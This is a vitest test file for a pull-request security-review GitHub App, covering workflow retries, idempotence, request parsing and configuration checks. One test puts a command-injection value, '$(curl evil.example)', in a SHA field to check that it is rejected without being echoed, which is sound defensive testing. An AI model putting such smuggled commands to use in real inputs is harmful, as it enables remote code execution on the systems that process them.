import { mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { ConfigError, FindingSchema, type Finding } from '@codewarden/core';
import { reviewDispatchInputs, type ReviewRequest } from '@codewarden/github-app';
import { loadWorkerConfig } from './config.js';
import type { GitHubApi } from './github.js';
import { CHECK_NAME, createGitHubActivities, REVIEW_FAILED_TITLE } from './github-activities.js';
import type { ReviewActivities, ScanResult, TriageResult } from './review-contract.js';
import {
  checkHostedConfig,
  MAX_REQUEST_BYTES,
  ONE_SHOT_RETRIES,
  parseReviewOnceRequest,
  runReviewOnce,
} from './review-once.js';
import type { StoredReport } from './scan.js';

const request: ReviewRequest = {
  deliveryId: 'delivery-1',
  installationId: 99,
  repositoryId: 42,
  repositoryFullName: 'octo-org/demo-repo',
  repositoryPrivate: true,
  pullNumber: 7,
  action: 'synchronize',
  headSha: 'a'.repeat(40),
  baseSha: 'b'.repeat(40),
  fromFork: false,
};
const WORKFLOW_ID = `review:42:7:${'a'.repeat(40)}`;
const SLUG = 'codewarden-review';
const BOT = `${SLUG}[bot]`;

const silentLog = { info: () => undefined, warn: () => undefined };

const COMPLETE: ScanResult = {
  reportId: 'report.json',
  findingCount: 1,
  complete: true,
  failedScanners: [],
};
const SKIPPED: TriageResult = {
  status: 'skipped',
  triagedCount: 0,
  costUsd: 0,
  budgetExhausted: false,
};

/** An error with a given name, as the activities throw them (Temporal maps names to types). */
const named = (name: string): Error => Object.assign(new Error(name), { name });

/** Fake activities that record their calls; `scanErrors` are thrown by successive scans. */
function fakeActivities(options: { scanErrors?: Error[]; startError?: Error } = {}) {
  const calls: string[] = [];
  const scanErrors = [...(options.scanErrors ?? [])];
  const activities: ReviewActivities = {
    startCheckRun: () => {
      calls.push('startCheckRun');
      return options.startError === undefined
        ? Promise.resolve({ checkRunId: 5 })
        : Promise.reject(options.startError);
    },
    checkout: () => {
      calls.push('checkout');
      return Promise.resolve({ workspace: '/tmp/review-x', diffBase: 'c'.repeat(40) });
    },
    scan: ({ diffBase }) => {
      calls.push(`scan:${diffBase.slice(0, 1)}`);
      const error = scanErrors.shift();
      return error === undefined ? Promise.resolve(COMPLETE) : Promise.reject(error);
    },
    triage: ({ reportId }) => {
      calls.push(`triage:${reportId}`);
      return Promise.resolve(SKIPPED);
    },
    postReview: ({ checkRunId }) => {
      calls.push(`postReview:${String(checkRunId)}`);
      return Promise.resolve({ conclusion: 'failure', commentsPosted: 1 });
    },
    concludeCheckRun: ({ conclusion, reason }) => {
      calls.push(`concludeCheckRun:${conclusion}:${reason}`);
      return Promise.resolve();
    },
    cleanup: ({ workspace }) => {
      calls.push(`cleanup:${workspace}`);
      return Promise.resolve();
    },
  };
  return { activities, calls };
}

describe('runReviewOnce with fake activities', () => {
  it('runs the workflow steps in order and returns the posted outcome', async () => {
    const { activities, calls } = fakeActivities();
    const outcome = await runReviewOnce(request, {
      activities,
      reviewCompleted: () => Promise.resolve(false),
      log: silentLog,
    });
    expect(outcome).toEqual({
      status: 'reviewed',
      conclusion: 'failure',
      findingCount: 1,
      commentsPosted: 1,
    });
    expect(calls).toEqual([
      'startCheckRun',
      'checkout',
      'scan:c',
      'triage:report.json',
      'postReview:5',
      'cleanup:/tmp/review-x',
    ]);
  });

  it('concludes the check run neutral, cleans up and rethrows when the scan fails', async () => {
    const { activities, calls } = fakeActivities({ scanErrors: [named('ConfigError')] });
    const waits: number[] = [];
    await expect(
      runReviewOnce(request, {
        activities,
        reviewCompleted: () => Promise.resolve(false),
        log: silentLog,
        sleep: (ms) => {
          waits.push(ms);
          return Promise.resolve();
        },
      }),
    ).rejects.toThrow('ConfigError');
    // Non-retryable: one attempt only.
    expect(calls).toEqual([
      'startCheckRun',
      'checkout',
      'scan:c',
      'concludeCheckRun:neutral:review-failed',
      'cleanup:/tmp/review-x',
    ]);
    expect(waits).toEqual([]);
  });

  it('retries a retryable step with the workflow attempt count, then fails neutral', async () => {
    const { activities, calls } = fakeActivities({
      scanErrors: [named('ScannerCrash'), named('ScannerCrash'), named('ScannerCrash')],
    });
    const waits: number[] = [];
    await expect(
      runReviewOnce(request, {
        activities,
        reviewCompleted: () => Promise.resolve(false),
        log: silentLog,
        sleep: (ms) => {
          waits.push(ms);
          return Promise.resolve();
        },
      }),
    ).rejects.toThrow('ScannerCrash');
    expect(calls.filter((call) => call.startsWith('scan'))).toHaveLength(
      ONE_SHOT_RETRIES.scan.attempts,
    );
    expect(waits).toEqual([30_000, 60_000]);
    expect(calls).toContain('concludeCheckRun:neutral:review-failed');
  });

  it('recovers when a retry succeeds', async () => {
    const { activities, calls } = fakeActivities({ scanErrors: [named('ScannerCrash')] });
    const outcome = await runReviewOnce(request, {
      activities,
      reviewCompleted: () => Promise.resolve(false),
      log: silentLog,
      sleep: () => Promise.resolve(),
    });
    expect(outcome.status).toBe('reviewed');
    expect(calls).not.toContain('concludeCheckRun:neutral:review-failed');
  });

  it('does nothing for a commit whose review already finished', async () => {
    const { activities, calls } = fakeActivities();
    expect(
      await runReviewOnce(request, {
        activities,
        reviewCompleted: () => Promise.resolve(true),
        log: silentLog,
      }),
    ).toEqual({ status: 'already-reviewed' });
    expect(calls).toEqual([]);
  });

  it('fails without a check run to conclude when the check run cannot be created', async () => {
    const { activities, calls } = fakeActivities({ startError: named('NotImplementedError') });
    await expect(
      runReviewOnce(request, {
        activities,
        reviewCompleted: () => Promise.resolve(false),
        log: silentLog,
      }),
    ).rejects.toThrow('NotImplementedError');
    expect(calls).toEqual(['startCheckRun']);
  });
});

const SAST: Finding = FindingSchema.parse({
  id: '1'.repeat(32),
  category: 'sast',
  tool: 'semgrep',
  ruleId: 'codewarden.js.sql-injection',
  title: 'SQL built from request input',
  message: 'Query uses req.query.',
  scannerSeverity: 'high',
  location: { path: 'src/server.js', startLine: 12, endLine: 12 },
  cwe: [],
  owasp: [],
  inDiff: true,
  provenance: { runIndex: 0, resultIndex: 0, scannerVersion: '1.0.0' },
});

interface FakeCheckRun {
  id: number;
  external_id: string | null;
  status: string;
  conclusion: string | null;
  app: { slug: string };
  output: { title: string | null };
}

/**
 * A stateful fake of the GitHub REST calls the review makes: check runs and reviews persist
 * between runs, so a second run sees what the first one left.
 */
function statefulGitHub() {
  const checkRuns: FakeCheckRun[] = [];
  const reviews: { body: string; user: { login: string } }[] = [];
  const routes: string[] = [];
  const api: GitHubApi = {
    request: (route, params) => {
      routes.push(route);
      const answer = (data: unknown) => Promise.resolve({ status: 200, data });
      switch (route) {
        case 'GET /repos/{owner}/{repo}/commits/{ref}/check-runs':
          expect(params.check_name).toBe(CHECK_NAME);
          return answer({ check_runs: checkRuns });
        case 'POST /repos/{owner}/{repo}/check-runs': {
          const run: FakeCheckRun = {
            id: checkRuns.length + 1,
            external_id: typeof params.external_id === 'string' ? params.external_id : null,
            status: 'in_progress',
            conclusion: null,
            app: { slug: SLUG },
            output: { title: 'Reviewing' },
          };
          checkRuns.push(run);
          return answer(run);
        }
        case 'PATCH /repos/{owner}/{repo}/check-runs/{check_run_id}': {
          const run = checkRuns.find((candidate) => candidate.id === params.check_run_id);
          if (run === undefined) return Promise.reject(new Error('no such check run'));
          run.status = 'completed';
          run.conclusion = typeof params.conclusion === 'string' ? params.conclusion : null;
          const output = params.output as { title?: unknown } | undefined;
          run.output = { title: typeof output?.title === 'string' ? output.title : null };
          return answer(run);
        }
        case 'GET /repos/{owner}/{repo}/pulls/{pull_number}/comments':
          return answer([]);
        case 'GET /repos/{owner}/{repo}/pulls/{pull_number}/reviews':
          return answer(reviews);
        case 'POST /repos/{owner}/{repo}/pulls/{pull_number}/reviews':
          reviews.push({ body: String(params.body), user: { login: BOT } });
          return answer({ id: reviews.length });
        default:
          return Promise.reject(new Error(`unexpected request ${route}`));
      }
    },
  };
  const github = { api: () => api, appSlug: () => Promise.resolve(SLUG) };
  return { github, checkRuns, reviews, routes };
}

/** Real GitHub activities over the stateful fake; checkout writes a report with one finding. */
function realisticActivities(
  github: ReturnType<typeof statefulGitHub>['github'],
  scanError?: Error,
) {
  const githubActivities = createGitHubActivities({ github });
  const activities: ReviewActivities = {
    startCheckRun: (req) => githubActivities.startCheckRun(req),
    checkout: () => {
      const workspace = mkdtempSync(join(tmpdir(), 'codewarden-once-'));
      const report: StoredReport = {
        findings: [SAST],
        complete: true,
        failedScanners: [],
        changedFiles: [{ path: 'src/server.js', addedLines: [{ start: 10, end: 20 }] }],
        diffProblems: [],
      };
      writeFileSync(join(workspace, 'report.json'), JSON.stringify(report));
      writeFileSync(join(workspace, 'secrets.json'), '[]');
      writeFileSync(
        join(workspace, 'triage.json'),
        JSON.stringify({ status: 'skipped', reason: 'no-credentials' }),
      );
      return Promise.resolve({ workspace, diffBase: 'b'.repeat(40) });
    },
    scan: () => (scanError === undefined ? Promise.resolve(COMPLETE) : Promise.reject(scanError)),
    triage: () => Promise.resolve(SKIPPED),
    postReview: (input) => githubActivities.postReview(input),
    concludeCheckRun: (input) => githubActivities.concludeCheckRun(input),
    cleanup: () => Promise.resolve(),
  };
  return {
    activities,
    reviewCompleted: (req: ReviewRequest) => githubActivities.reviewCompleted(req),
  };
}

describe('runReviewOnce with the real GitHub activities', () => {
  it('is idempotent: a second run for the same commit posts nothing and creates no check run', async () => {
    const state = statefulGitHub();
    const first = await runReviewOnce(request, {
      ...realisticActivities(state.github),
      log: silentLog,
    });
    expect(first).toMatchObject({ status: 'reviewed', conclusion: 'failure', commentsPosted: 1 });
    expect(state.checkRuns).toHaveLength(1);
    expect(state.checkRuns[0]).toMatchObject({
      external_id: WORKFLOW_ID,
      status: 'completed',
      conclusion: 'failure',
    });
    expect(state.reviews).toHaveLength(1);

    const second = await runReviewOnce(request, {
      ...realisticActivities(state.github),
      log: silentLog,
    });
    expect(second).toEqual({ status: 'already-reviewed' });
    expect(state.checkRuns).toHaveLength(1);
    expect(state.reviews).toHaveLength(1);
  });

  it('runs again after a failed review, which it concluded neutral', async () => {
    const state = statefulGitHub();
    await expect(
      runReviewOnce(request, {
        ...realisticActivities(state.github, named('ConfigError')),
        log: silentLog,
      }),
    ).rejects.toThrow('ConfigError');
    expect(state.checkRuns).toEqual([
      expect.objectContaining({
        status: 'completed',
        conclusion: 'neutral',
        output: { title: REVIEW_FAILED_TITLE },
      }),
    ]);
    expect(state.reviews).toHaveLength(0);

    const retry = await runReviewOnce(request, {
      ...realisticActivities(state.github),
      log: silentLog,
    });
    expect(retry.status).toBe('reviewed');
    expect(state.checkRuns.map((run) => run.conclusion)).toEqual(['neutral', 'failure']);
    expect(state.reviews).toHaveLength(1);
  });

  it("doesn't take another App's check run with the same ID as a finished review", async () => {
    const state = statefulGitHub();
    state.checkRuns.push({
      id: 100,
      external_id: WORKFLOW_ID,
      status: 'completed',
      conclusion: 'success',
      app: { slug: 'someone-else' },
      output: { title: 'All clear' },
    });
    const outcome = await runReviewOnce(request, {
      ...realisticActivities(state.github),
      log: silentLog,
    });
    expect(outcome.status).toBe('reviewed');
    expect(state.reviews).toHaveLength(1);
  });
});

describe('parseReviewOnceRequest', () => {
  it('reads the workflow inputs written by review.yml, or a review request', () => {
    expect(parseReviewOnceRequest(JSON.stringify(reviewDispatchInputs(request)))).toEqual(request);
    expect(parseReviewOnceRequest(JSON.stringify(request))).toEqual(request);
  });

  it('refuses invalid requests with field names only', () => {
    const hostile = '$(curl evil.example)';
    const inputs = { ...reviewDispatchInputs(request), head_sha: hostile };
    try {
      parseReviewOnceRequest(JSON.stringify(inputs));
      expect.unreachable('expected a ConfigError');
    } catch (error) {
      expect(error).toBeInstanceOf(ConfigError);
      expect(String(error)).toContain('request.head_sha');
      expect(String(error)).not.toContain(hostile);
    }
    expect(() => parseReviewOnceRequest('not json')).toThrow(ConfigError);
    expect(() => parseReviewOnceRequest(' '.repeat(MAX_REQUEST_BYTES + 1))).toThrow(ConfigError);
  });
});

describe('checkHostedConfig', () => {
  const docker = loadWorkerConfig({});
  // Test-only key, assembled at runtime so secret scanners stay quiet.
  const OPENAI_KEY = ['sk', 'test', 'x'.repeat(24)].join('-');
  const openai = { CODEWARDEN_TRIAGE_PROVIDER: 'openai', OPENAI_API_KEY: OPENAI_KEY };

  it('requires the Docker sandbox', () => {
    expect(() => checkHostedConfig(loadWorkerConfig({ CODEWARDEN_SANDBOX: 'local' }), {})).toThrow(
      'CODEWARDEN_SANDBOX',
    );
  });

  it('runs without triage when no credentials are set', () => {
    expect(checkHostedConfig(docker, {})).toEqual({ triage: 'off' });
  });

  it('refuses capped triage without the Postgres ledger, never echoing the key', () => {
    try {
      checkHostedConfig(docker, openai);
      expect.unreachable('expected a ConfigError');
    } catch (error) {
      expect(error).toBeInstanceOf(ConfigError);
      expect(String(error)).toContain('DATABASE_URL');
      expect(String(error)).not.toContain(OPENAI_KEY);
    }
    expect(
      checkHostedConfig(docker, { ...openai, DATABASE_URL: 'postgres://u:p@db.invalid/x' }),
    ).toEqual({ triage: 'capped' });
  });
});
